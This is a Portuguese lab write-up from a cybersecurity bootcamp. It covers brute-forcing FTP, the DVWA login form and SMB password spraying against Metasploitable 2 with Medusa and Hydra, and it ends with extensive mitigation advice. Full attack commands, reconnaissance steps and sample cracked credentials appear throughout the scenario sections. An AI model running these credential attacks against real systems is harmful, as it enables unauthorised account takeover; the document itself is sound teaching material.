# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático do desafio **Cibersegurança do Zero à Prática** (DIO / Santander).
> Laboratório controlado de ataques de força bruta em **FTP**, **formulário web (DVWA)** e **SMB (password spraying)**, com documentação de comandos, wordlists, validação de acessos e medidas de mitigação.

---

## ⚠️ Aviso Legal (Disclaimer)

Todas as técnicas descritas aqui foram executadas em um **laboratório isolado e de minha propriedade**, com máquinas virtuais em rede interna (host-only), **sem qualquer acesso à internet ou a sistemas de terceiros**.

> Ataques de força bruta contra sistemas que você não possui ou para os quais não tem **autorização formal por escrito** são **crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei nº 14.155/2021). Este material tem finalidade **exclusivamente educacional e defensiva**.

---

## 📌 Sumário

1. [Objetivos de aprendizagem](#-objetivos-de-aprendizagem)
2. [O que é um ataque de força bruta](#-o-que-é-um-ataque-de-força-bruta)
3. [Ferramentas utilizadas](#-ferramentas-utilizadas)
4. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
5. [Passo 1 — Configuração do ambiente](#-passo-1--configuração-do-ambiente)
6. [Passo 2 — Reconhecimento com Nmap](#-passo-2--reconhecimento-com-nmap)
7. [Passo 3 — Wordlists](#-passo-3--wordlists)
8. [Cenário A — Força bruta em FTP](#-cenário-a--força-bruta-em-ftp)
9. [Cenário B — Força bruta em formulário web (DVWA)](#-cenário-b--força-bruta-em-formulário-web-dvwa)
10. [Cenário C — Password spraying em SMB](#-cenário-c--password-spraying-em-smb)
11. [Validação dos acessos obtidos](#-validação-dos-acessos-obtidos)
12. [Medidas de mitigação e prevenção](#-medidas-de-mitigação-e-prevenção)
13. [Limitações do Medusa e dicas finais](#-limitações-do-medusa-e-dicas-finais)
14. [Reflexões e aprendizados](#-reflexões-e-aprendizados)
14. [Estrutura do repositório](#-estrutura-do-repositório)
15. [Referências](#-referências)

---

## 🎯 Objetivos de aprendizagem

Ao final deste projeto eu era capaz de:

- Compreender ataques de força bruta em diferentes serviços (FTP, Web e SMB);
- Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- Usar o **GitHub** como portfólio técnico.

---

## 🎓 Trilha de aulas (mapa do conteúdo)

Este projeto segue diretamente as aulas do módulo. Cada tópico abaixo está documentado em uma seção deste repositório:

| # | Aula | Onde está documentada |
|---|---|---|
| 1 | Ambiente com Kali Linux e Metasploitable 2 | [Passo 1 — Configuração do ambiente](#-passo-1--configuração-do-ambiente) · [config/](config/ambiente-virtualbox.md) |
| 2 | Alcançando a Máquina Vulnerável no Metasploitable 2 | [Passo 2 — Reconhecimento com Nmap](#-passo-2--reconhecimento-com-nmap) |
| 3 | Criando Arquivos de Usuários e Senhas Comuns | [Passo 3 — Wordlists](#-passo-3--wordlists) |
| 4 | Ataques de Força Bruta em Formulários de Login Web | [Cenário B — DVWA](#-cenário-b--força-bruta-em-formulário-web-dvwa) |
| 5 | Criação de Wordlists | [Passo 3 — Wordlists](#-passo-3--wordlists) · [scripts/gerar-wordlist.sh](scripts/gerar-wordlist.sh) |
| 6 | Utilizando o Medusa para Simular Combinações de Acesso | [Cenário A — FTP](#-cenário-a--força-bruta-em-ftp) |
| 7 | Ataque em Cadeia: Enumeração SMB e Password Spraying | [Cenário C — SMB](#-cenário-c--password-spraying-em-smb) |
| 8 | Simulando um Cenário Corporativo Mal Configurado | [Cenário C — SMB](#-cenário-c--password-spraying-em-smb) |
| 9 | Criando uma Lista de Usuários | [C.1 Enumeração de usuários](#c1-enumeração-de-usuários) |
| 10 | Testando o Acesso Utilizando Smbclient | [Validação dos acessos obtidos](#-validação-dos-acessos-obtidos) |
| 11 | Encerramento | [Medidas de mitigação](#-medidas-de-mitigação-e-prevenção) · [Reflexões](#-reflexões-e-aprendizados) |
| Extra | Limitações do Medusa e Dicas Finais | [Limitações do Medusa](#-limitações-do-medusa-e-dicas-finais) |

---

## 🧠 O que é um ataque de força bruta

Força bruta é a tentativa de descobrir uma credencial (senha, chave, token) **testando sistematicamente várias combinações** até acertar. As variações mais comuns:

| Técnica | Descrição | Quando usar |
|---|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres | Senhas muito curtas |
| **Ataque de dicionário** | Testa senhas de uma lista pré-definida (wordlist) | Senhas humanas/previsíveis |
| **Credential stuffing** | Reutiliza pares usuário:senha vazados em outros serviços | Reuso de senha |
| **Password spraying** | Testa **poucas senhas comuns** contra **muitos usuários** | Evitar bloqueio de conta por tentativas |

O **password spraying** inverte a lógica do ataque clássico: em vez de muitas senhas em uma conta (o que dispara bloqueios), usa 1–2 senhas muito comuns em centenas de contas. É silencioso e eficaz contra políticas fracas.

---

## 🛠 Ferramentas utilizadas

| Ferramenta | Função |
|---|---|
| **VirtualBox** | Virtualização das máquinas do laboratório |
| **Kali Linux** | Máquina atacante (distro de pentest) |
| **Metasploitable 2** | Máquina alvo propositalmente vulnerável |
| **DVWA** | Aplicação web vulnerável (já incluída no Metasploitable 2) |
| **Medusa** | Brute-forcer paralelo e modular (FTP, HTTP, SMB, SSH, etc.) |
| **Nmap** | Descoberta de hosts e serviços (reconhecimento) |
| **enum4linux / smbclient** | Enumeração de usuários e compartilhamentos SMB |

### Por que o Medusa?

O Medusa é um dos três grandes brute-forcers (ao lado de Hydra e Ncrack). Vantagens:

- **Modular**: cada protocolo é um módulo `.mod` independente;
- **Paralelo e baseado em threads**: testa vários hosts/usuários/senhas simultaneamente;
- **Entrada flexível**: aceita alvo, usuário e senha como valor único (`-u`/`-p`), arquivo (`-U`/`-P`) ou combinações.

Sintaxe geral:

```bash
medusa -h <alvo> -U <usuarios.txt> -P <senhas.txt> -M <modulo> [opções]
```

| Flag | Significado |
|---|---|
| `-h` / `-H` | host único / arquivo de hosts |
| `-u` / `-U` | usuário único / arquivo de usuários |
| `-p` / `-P` | senha única / arquivo de senhas |
| `-M` | módulo do serviço (`ftp`, `http`, `smbnt`, `ssh`...) |
| `-t` | nº de logins em paralelo |
| `-n` | porta customizada |
| `-f` | para no primeiro par válido por host |
| `-O` | arquivo de log de saída |
| `-v` | verbosidade (6 = máxima) |

---

## 🧱 Arquitetura do laboratório

```
┌─────────────────────────────────────────────────────────┐
│                    VirtualBox (Host)                      │
│                                                           │
│   ┌───────────────────┐        ┌──────────────────────┐  │
│   │   Kali Linux      │        │   Metasploitable 2   │  │
│   │   (ATACANTE)      │        │   (ALVO)             │  │
│   │                   │        │                      │  │
│   │  Medusa, Nmap     │◄──────►│  FTP (21)            │  │
│   │  enum4linux       │  Rede  │  SMB (139/445)       │  │
│   │                   │ interna│  HTTP/DVWA (80)      │  │
│   │  192.168.56.10    │host-only│  192.168.56.20      │  │
│   └───────────────────┘        └──────────────────────┘  │
│                                                           │
│          ❌ SEM acesso à internet (rede isolada)         │
└─────────────────────────────────────────────────────────┘
```

> Os IPs acima são exemplos. No seu ambiente, confirme-os com `ip a` (Kali) e `ifconfig` (Metasploitable).

---

## 🚀 Passo 1 — Configuração do ambiente

### 1.1 Baixar as imagens

- **Kali Linux** (imagem pronta para VirtualBox): https://www.kali.org/get-kali/#kali-virtual-machines
- **Metasploitable 2**: https://sourceforge.net/projects/metasploitable/

### 1.2 Criar a rede isolada (host-only / interna)

No VirtualBox, para cada VM, em **Configurações → Rede → Adaptador 1**:

- **Conectado a:** `Rede interna` (ou `Rede host-only`)
- **Nome:** `labsec` (o mesmo nas duas VMs)

Isso garante que as VMs só conversem entre si, sem exposição à internet.

### 1.3 Credenciais padrão

| VM | Usuário | Senha |
|---|---|---|
| Kali Linux | `kali` | `kali` |
| Metasploitable 2 | `msfadmin` | `msfadmin` |

### 1.4 Descobrir os IPs

```bash
# Na Kali
ip a

# No Metasploitable 2 (login msfadmin/msfadmin)
ifconfig
```

Teste a conectividade:

```bash
ping -c 3 192.168.56.20
```

📷 *Screenshot sugerida:* `images/01-rede-ping.png`

---

## 🔎 Passo 2 — Reconhecimento com Nmap

Antes de atacar, mapeie os serviços abertos no alvo:

```bash
# Varredura rápida de portas + versões de serviço
nmap -sV 192.168.56.20

# Varredura completa com detecção de SO e scripts padrão
nmap -A -T4 192.168.56.20
```

Saída esperada (resumida) no Metasploitable 2:

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
80/tcp   open  http        Apache httpd 2.2.8  (DVWA)
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
```

📷 *Screenshot sugerida:* `images/02-nmap.png`

---

## 📝 Passo 3 — Wordlists

Wordlists são o "dicionário" do ataque. Neste repositório criei listas enxutas e didáticas (ver pasta [`/wordlists`](wordlists)):

- [`usuarios.txt`](wordlists/usuarios.txt) — usuários comuns e os reais do Metasploitable 2;
- [`senhas.txt`](wordlists/senhas.txt) — senhas fracas e padrões;
- [`senhas-spray.txt`](wordlists/senhas-spray.txt) — 2 senhas para o password spraying.

O Kali já traz wordlists famosas em `/usr/share/wordlists/` (ex.: `rockyou.txt`, após `gunzip rockyou.txt.gz`). Para o laboratório, listas pequenas são mais rápidas e didáticas.

Script para gerar uma wordlist customizada a partir de um alvo: [`scripts/gerar-wordlist.sh`](scripts/gerar-wordlist.sh).

---

## 🅰 Cenário A — Força bruta em FTP

O Metasploitable 2 roda `vsftpd 2.3.4` na porta 21.

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 -f -v 6 \
       -O logs/ftp-medusa.log
```

Explicando: testa cada usuário de `usuarios.txt` contra cada senha de `senhas.txt` no módulo `ftp`, com 4 conexões paralelas (`-t 4`), parando no primeiro acerto por host (`-f`).

Resultado esperado — credencial válida encontrada:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

Script pronto: [`scripts/forca-bruta-ftp.sh`](scripts/forca-bruta-ftp.sh)
📷 *Screenshot sugerida:* `images/03-ftp-medusa-success.png`

---

## 🅱 Cenário B — Força bruta em formulário web (DVWA)

O DVWA fica em `http://192.168.56.20/dvwa` (login inicial: `admin` / `password`). Ajuste o **nível de segurança para `Low`** em *DVWA Security*.

### Entendendo o formulário

A página **Brute Force** do DVWA envia um **GET** assim:

```
/dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login
```

O Medusa substitui `^USER^` e `^PASS^` pelas tentativas. Precisamos também enviar o **cookie de sessão** (`PHPSESSID`) e identificar a **mensagem de falha** (`Username and/or password incorrect.`).

### Capturando o cookie

No navegador logado (DevTools → Application → Cookies) copie `PHPSESSID` e `security=low`.

### Comando

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m DIR:/dvwa/vulnerabilities/brute/index.php \
       -m METHOD:GET \
       -m FORM-DATA:"username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect." \
       -m COOKIE:"PHPSESSID=COLE_AQUI; security=low" \
       -t 2 -v 6 \
       -O logs/dvwa-medusa.log
```

> O módulo `http` do Medusa varia entre versões. Se os parâmetros `-m FORM-DATA`/`DENY-SIGNAL` não funcionarem na sua build, o **Hydra** resolve o mesmo cenário com `http-get-form` (comando alternativo abaixo).

Alternativa com Hydra (mesmo cenário):

```bash
hydra 192.168.56.20 http-get-form \
  "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: PHPSESSID=COLE_AQUI; security=low" \
  -L wordlists/usuarios.txt -P wordlists/senhas.txt -t 2 -f
```

Resultado esperado: `admin : password`.

Script pronto: [`scripts/forca-bruta-dvwa.sh`](scripts/forca-bruta-dvwa.sh)
📷 *Screenshot sugerida:* `images/04-dvwa-success.png`

---

## 🅲 Cenário C — Password spraying em SMB

### C.1 Enumeração de usuários

Antes do spray, descubra **quais contas existem** no Samba do Metasploitable:

```bash
# Lista usuários, grupos e compartilhamentos
enum4linux -a 192.168.56.20

# Listar compartilhamentos sem senha
smbclient -L //192.168.56.20 -N
```

Usuários típicos revelados: `msfadmin`, `user`, `service`, `postgres`, etc. Salve-os em `wordlists/usuarios.txt`.

📷 *Screenshot sugerida:* `images/05-enum4linux.png`

### C.2 O spray

Password spraying = **poucas senhas × muitos usuários**. Usamos `senhas-spray.txt` (ex.: `msfadmin`, `user`):

```bash
medusa -h 192.168.56.20 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas-spray.txt \
       -M smbnt \
       -t 1 -v 6 \
       -O logs/smb-spray.log
```

> `-t 1` (uma tentativa por vez) imita o comportamento "lento e baixo" de um atacante real que quer evitar alarmes e bloqueios.

Resultado esperado:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.20 User: user Password: user [SUCCESS]
```

Script pronto: [`scripts/forca-bruta-smb.sh`](scripts/forca-bruta-smb.sh)
📷 *Screenshot sugerida:* `images/06-smb-spray-success.png`

---

## ✅ Validação dos acessos obtidos

Encontrar a credencial não basta — é preciso **provar que ela funciona**.

**FTP:**
```bash
ftp 192.168.56.20
# Name: msfadmin / Password: msfadmin
ftp> ls
```

**SMB:**
```bash
smbclient //192.168.56.20/tmp -U msfadmin
# digite a senha quando solicitado
```

**Web (DVWA):** logar com `admin:password` na página Brute Force e observar a mensagem `Welcome to the password protected area admin`.

📷 *Screenshot sugerida:* `images/07-validacao-acesso.png`

---

## 🛡 Medidas de mitigação e prevenção

O objetivo defensivo do exercício. Como impedir, na prática, cada ataque:

### Controles de autenticação
- **Políticas de senha forte**: mínimo 12–14 caracteres, complexidade, e bloqueio de senhas vazadas (ex.: checagem contra HaveIBeenPwned).
- **Autenticação multifator (MFA/2FA)**: anula a força bruta mesmo com a senha correta.
- **Bloqueio de conta / backoff**: travar após N tentativas falhas (ex.: 5) e aumentar o tempo entre tentativas.
- **CAPTCHA** em formulários web após tentativas falhas.

### Controles de rede e serviço
- **Rate limiting** por IP (ex.: `fail2ban`, que lê logs e bane IPs automaticamente).
- **Restringir exposição**: serviços como SMB/FTP nunca na internet; usar VPN e firewall.
- **Desativar serviços legados e inseguros** (FTP em texto claro → usar SFTP/FTPS; SMBv1 → desativar).
- **Trocar portas padrão** reduz ruído automatizado (segurança por obscuridade — complementar, nunca única defesa).

### Monitoramento e resposta
- **Logging e alertas** de múltiplas falhas de login (SIEM).
- **Detecção de password spraying**: alertar sobre **1 senha falhando em muitas contas** no mesmo intervalo (a assinatura clássica do spray).
- **Contas de serviço** com senhas longas e aleatórias, idealmente geridas por cofre (vault).

| Ataque demonstrado | Mitigação principal |
|---|---|
| Força bruta FTP | Desativar FTP claro, usar SFTP + MFA + fail2ban |
| Força bruta Web (DVWA) | Lockout, CAPTCHA, rate limiting, MFA |
| Password spraying SMB | MFA, detecção de spray, senhas fortes, não expor SMB |

---

## 🧩 Limitações do Medusa e dicas finais

Pontos observados ao usar a ferramenta (aula extra):

- **Módulo HTTP é sensível à versão**: o suporte a formulários web (`FORM-DATA`/`DENY-SIGNAL`) varia entre builds do Medusa. Para força bruta em web, o **Hydra** (`http-get-form`) costuma ser mais previsível — por isso incluí o comando alternativo no [Cenário B](#-cenário-b--força-bruta-em-formulário-web-dvwa).
- **Velocidade × bloqueio**: subir muito o `-t` (threads) acelera, mas dispara bloqueios de conta e alertas. Em password spraying, `-t 1` é intencional para passar despercebido.
- **Depende da qualidade da wordlist**: o Medusa não "adivinha" senhas — ele só testa o que está na lista. Uma wordlist ruim = ataque sem resultado. Daí a importância da aula de criação de wordlists.
- **Serviços com rate limiting/CAPTCHA** travam a ferramenta — ela brilha contra serviços legados e mal configurados (como o Metasploitable 2), não contra sistemas modernos endurecidos.
- **Dica**: use `-O arquivo.log` sempre, para guardar a evidência do `ACCOUNT FOUND`, e `-f` para parar no primeiro acerto e economizar tempo.

---

## 💭 Reflexões e aprendizados

- A **maior vulnerabilidade** não foi técnica, e sim humana: **senhas fracas e reutilizadas**. Todas as credenciais caíram com wordlists pequenas.
- O **password spraying** me mostrou que "contar tentativas por conta" não basta como defesa — a detecção precisa olhar o padrão **por senha, entre contas**.
- A **enumeração** (Nmap + enum4linux) é o que torna o ataque eficiente: sem conhecer usuários e serviços, a força bruta vira um tiro no escuro.
- Do lado defensivo, **MFA é o controle de maior impacto**: mesmo com a senha correta em mãos, o atacante não entra.
- Ferramentas como o Medusa são **dual-use**: as mesmas que um atacante usa, o time de defesa usa para **auditar a própria postura** e encontrar senhas fracas antes que outros as encontrem.

---

## 📁 Estrutura do repositório

```
.
├── README.md                      # Este documento
├── wordlists/
│   ├── usuarios.txt               # Usuários para o ataque
│   ├── senhas.txt                 # Senhas fracas (dicionário)
│   └── senhas-spray.txt           # Senhas para password spraying
├── scripts/
│   ├── forca-bruta-ftp.sh         # Ataque FTP com Medusa
│   ├── forca-bruta-dvwa.sh        # Ataque ao formulário DVWA
│   ├── forca-bruta-smb.sh         # Password spraying SMB
│   └── gerar-wordlist.sh          # Gerador de wordlist customizada
├── config/
│   └── ambiente-virtualbox.md     # Guia detalhado de configuração das VMs
├── logs/
│   └── .gitkeep                   # Saídas do Medusa (-O) vão aqui
└── images/
    └── README.md                  # Onde colocar as capturas de tela
```

---

## 📚 Referências

- [Kali Linux – Site Oficial](https://www.kali.org)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação (Foofus)](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 – Guia de exploração (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [OWASP – Blocking Brute Force Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
- Lei nº 12.737/2012 e Lei nº 14.155/2021 (legislação brasileira sobre crimes cibernéticos)

---

<p align="center">
  Projeto desenvolvido para o bootcamp <strong>Santander — Cibersegurança do Zero à Prática</strong> (DIO).<br>
  Uso estritamente educacional em ambiente controlado. 🛡️
</p>
